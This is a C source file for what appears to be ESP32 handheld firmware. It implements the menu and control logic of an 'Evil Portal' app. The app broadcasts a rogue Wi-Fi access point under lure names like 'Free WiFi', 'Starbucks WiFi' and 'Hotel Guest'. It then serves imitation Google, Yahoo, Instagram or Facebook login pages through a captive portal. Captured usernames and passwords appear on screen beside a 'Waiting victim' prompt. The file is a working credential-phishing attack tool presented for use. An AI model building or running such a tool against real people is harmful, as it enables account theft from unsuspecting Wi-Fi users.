#include "app.h"
#include "config.h"
#include "apps/wifi_common.h"
#include "apps/evil_portal.h"
#include "display/ssd1306.h"
#include "ui/ui.h"
#include "esp_wifi.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_log.h"
#include <stdio.h>
#include <string.h>

static const char *TAG = "app_evil_portal";

#define VIS_ROWS 4

static const char *const s_ssid_presets[] = {
    "Free WiFi",
    "Google Guest",
    "Starbucks WiFi",
    "Airport WiFi",
    "Hotel Guest",
    "Instagram",
    "Facebook",
    "Custom...",
};
#define PRESET_COUNT ((int)(sizeof(s_ssid_presets) / sizeof(s_ssid_presets[0])))
#define CUSTOM_INDEX (PRESET_COUNT - 1)

static const char *const s_site_names[] = {
    "Google",
    "Yahoo",
    "Instagram",
    "Facebook",
};
static const char s_site_glyphs[] = { 'G', 'Y', 'I', 'f' };

static const char s_charset[] =
    " ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_.!&";
#define CHARSET_LEN ((int)sizeof(s_charset) - 1)
#define KEY_DEL CHARSET_LEN
#define KEY_OK (CHARSET_LEN + 1)
#define KEY_COUNT (CHARSET_LEN + 2)

typedef enum {
    ST_NAME,
    ST_CUSTOM,
    ST_SITE,
    ST_RUN,
} portal_view_t;

static portal_view_t s_state;
static int s_name_sel;
static int s_name_top;
static int s_site_sel;
static int s_site_active;
static char s_ssid[33];
static char s_custom[33];
static int s_custom_len;
static int s_key_idx;
static int s_phase;
static int64_t s_last_draw_ms;

static void draw_name(void)
{
    ssd1306_clear();
    ui_header("Evil Portal");
    ui_text(2, 11, "Pick AP name");

    for (int r = 0; r < VIS_ROWS; r++) {
        int idx = s_name_top + r;
        if (idx >= PRESET_COUNT) {
            break;
        }
        int y = 20 + r * 9;
        if (idx == s_name_sel) {
            ssd1306_fill_rect(0, y, OLED_WIDTH, 8, true);
            ssd1306_draw_text(2, y, s_ssid_presets[idx], false);
        } else {
            ssd1306_draw_text(2, y, s_ssid_presets[idx], true);
        }
    }
    ui_footer("OK:pick hold:back");
    ssd1306_flush();
}

static void draw_site(void)
{
    ssd1306_clear();
    ui_header("Evil Portal");
    ui_text(2, 11, "Pick login page");

    for (int r = 0; r < PORTAL_SITE_COUNT; r++) {
        int y = 20 + r * 9;
        if (r == s_site_sel) {
            ssd1306_fill_rect(0, y, OLED_WIDTH, 8, true);
            ssd1306_draw_text(2, y, s_site_names[r], false);
        } else {
            ssd1306_draw_text(2, y, s_site_names[r], true);
        }
    }
    ui_footer("OK:start hold:back");
    ssd1306_flush();
}

static void draw_custom(void)
{
    char view[21];
    char hint[32];

    ssd1306_clear();
    ui_header("Custom AP Name");

    ssd1306_draw_rect(2, 12, 124, 11, true);
    if (s_custom_len <= 19) {
        memcpy(view, s_custom, (size_t)s_custom_len);
        view[s_custom_len] = '\0';
    } else {
        memcpy(view, s_custom + s_custom_len - 19, 19);
        view[19] = '\0';
    }
    ui_text(5, 14, view);
    if (s_custom_len <= 18) {
        int cx = 5 + s_custom_len * 6;
        ssd1306_fill_rect(cx, 14, 4, 7, true);
    }

    snprintf(hint, sizeof(hint), "UP/DN OK:add L:%d", s_custom_len);
    ui_text(2, 25, hint);

    if (s_key_idx < CHARSET_LEN) {
        char ch = s_charset[s_key_idx];
        if (ch == ' ') {
            ui_big_center(36, "SPC");
        } else {
            int x = (OLED_WIDTH - 10) / 2;
            ui_draw_scaled_char(x, 36, ch, 2, true);
        }
    } else if (s_key_idx == KEY_DEL) {
        ui_big_center(36, "DEL");
    } else {
        ui_big_center(36, "OK");
    }

    ui_footer("hold:back");
    ssd1306_flush();
}

static void draw_run(void)
{
    char line[48];
    char user[33] = {0};
    char pass[33] = {0};
    bool dns_up = false;
    bool http_up = false;
    int creds = portal_cred_count();
    if (creds > 0) {
        portal_get_last_cred(user, sizeof(user), pass, sizeof(pass));
    }
    portal_get_status(&dns_up, &http_up);

    int clients = 0;
    wifi_sta_list_t list;
    memset(&list, 0, sizeof(list));
    if (esp_wifi_ap_get_sta_list(&list) == ESP_OK) {
        clients = list.num;
    }

    ssd1306_clear();
    ui_header("EVIL PORTAL");

    const char *site_name = portal_site_name(s_site_active);
    ssd1306_draw_text(OLED_WIDTH - ssd1306_text_width(site_name) - 2, 2, site_name, false);

    snprintf(line, sizeof(line), "SSID:%.14s", s_ssid);
    ui_text(0, 11, line);

    snprintf(line, sizeof(line), "Site:%.9s Cli:%d", site_name, clients);
    ui_text(0, 19, line);

    snprintf(line, sizeof(line), "Cred:%d %s", creds, (dns_up && http_up) ? "Ready" : "Starting");
    ui_text(0, 27, line);

    int bob = (s_phase % 4 < 2) ? 0 : 1;
    int bx = 3;
    int by = 36 + bob;
    char glyph = s_site_glyphs[s_site_active % PORTAL_SITE_COUNT];
    if (creds > 0 && (s_phase % 2 == 0)) {
        ssd1306_fill_rect(bx, by, 17, 17, true);
        ui_draw_scaled_char(bx + 3, by + 1, glyph, 2, false);
    } else {
        ssd1306_draw_rect(bx, by, 17, 17, true);
        ui_draw_scaled_char(bx + 6, by + 1, glyph, 2, true);
    }

    if (creds > 0) {
        snprintf(line, sizeof(line), "U:%.15s", user);
        ui_text(24, 35, line);
        snprintf(line, sizeof(line), "P:%.15s", pass);
        ui_text(24, 44, line);
    } else {
        ui_text(24, 35, "Waiting victim");
        ui_text(24, 44, "192.168.4.1");
    }

    ui_footer("OK:page hold:back");
    ssd1306_flush();
}

static void start_run(void)
{
    portal_stop();

    esp_err_t err = wifi_switch_mode(WIFI_MODE_AP);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "mode switch failed: %s", esp_err_to_name(err));
    }
    wifi_ap_configure(s_ssid, 6, false);
    wifi_set_channel(6);
    wifi_ap_enable_captive_portal();

    portal_set_site(s_site_active);
    portal_reset();
    err = portal_start();
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "portal start failed: %s", esp_err_to_name(err));
    }

    s_state = ST_RUN;
    s_phase = 0;
    s_last_draw_ms = 0;
    draw_run();
}

static void finish_custom(void)
{
    memcpy(s_ssid, s_custom, sizeof(s_ssid));
    s_ssid[32] = '\0';
    s_state = ST_SITE;
    s_site_sel = 0;
    draw_site();
}

static void on_enter(void)
{
    s_state = ST_NAME;
    s_name_sel = 0;
    s_name_top = 0;
    s_site_sel = 0;
    s_site_active = 0;
    s_custom_len = 0;
    s_custom[0] = '\0';
    s_key_idx = 1;
    s_phase = 0;
    s_ssid[0] = '\0';

    wifi_switch_mode(WIFI_MODE_STA);
    draw_name();
}

static void on_leave(void)
{
    portal_stop();
    wifi_switch_mode(WIFI_MODE_STA);
    s_state = ST_NAME;
}

static void on_event(btn_event_t evt)
{
    switch (s_state) {
    case ST_NAME:
        if (evt == BTN_EVT_UP) {
            s_name_sel = (s_name_sel - 1 + PRESET_COUNT) % PRESET_COUNT;
        } else if (evt == BTN_EVT_DOWN) {
            s_name_sel = (s_name_sel + 1) % PRESET_COUNT;
        } else if (evt == BTN_EVT_SELECT) {
            if (s_name_sel == CUSTOM_INDEX) {
                s_custom_len = 0;
                s_custom[0] = '\0';
                s_key_idx = 1;
                s_state = ST_CUSTOM;
                draw_custom();
            } else {
                strncpy(s_ssid, s_ssid_presets[s_name_sel], sizeof(s_ssid) - 1);
                s_ssid[sizeof(s_ssid) - 1] = '\0';
                s_site_sel = 0;
                s_state = ST_SITE;
                draw_site();
            }
            return;
        } else {
            return;
        }
        if (s_name_sel < s_name_top) {
            s_name_top = s_name_sel;
        } else if (s_name_sel >= s_name_top + VIS_ROWS) {
            s_name_top = s_name_sel - VIS_ROWS + 1;
        }
        draw_name();
        break;

    case ST_CUSTOM:
        if (evt == BTN_EVT_UP) {
            s_key_idx = (s_key_idx - 1 + KEY_COUNT) % KEY_COUNT;
            draw_custom();
        } else if (evt == BTN_EVT_DOWN) {
            s_key_idx = (s_key_idx + 1) % KEY_COUNT;
            draw_custom();
        } else if (evt == BTN_EVT_SELECT) {
            if (s_key_idx == KEY_DEL) {
                if (s_custom_len > 0) {
                    s_custom_len--;
                    s_custom[s_custom_len] = '\0';
                }
                draw_custom();
            } else if (s_key_idx == KEY_OK) {
                if (s_custom_len > 0) {
                    finish_custom();
                }
            } else if (s_custom_len < 32) {
                s_custom[s_custom_len++] = s_charset[s_key_idx];
                s_custom[s_custom_len] = '\0';
                draw_custom();
            }
        }
        break;

    case ST_SITE:
        if (evt == BTN_EVT_UP) {
            s_site_sel = (s_site_sel - 1 + PORTAL_SITE_COUNT) % PORTAL_SITE_COUNT;
            draw_site();
        } else if (evt == BTN_EVT_DOWN) {
            s_site_sel = (s_site_sel + 1) % PORTAL_SITE_COUNT;
            draw_site();
        } else if (evt == BTN_EVT_SELECT) {
            s_site_active = s_site_sel;
            start_run();
        }
        break;

    case ST_RUN:
        if (evt == BTN_EVT_SELECT) {
            s_site_active = (s_site_active + 1) % PORTAL_SITE_COUNT;
            portal_set_site(s_site_active);
            draw_run();
        }
        break;
    }
}

static void on_tick(void)
{
    if (s_state != ST_RUN) {
        return;
    }
    int64_t now_ms = esp_timer_get_time() / 1000;
    if (now_ms - s_last_draw_ms >= 100) {
        s_last_draw_ms = now_ms;
        s_phase++;
        draw_run();
    }
}

const app_t app_evil_portal = {
    .name = "Evil Portal",
    .enter = on_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};
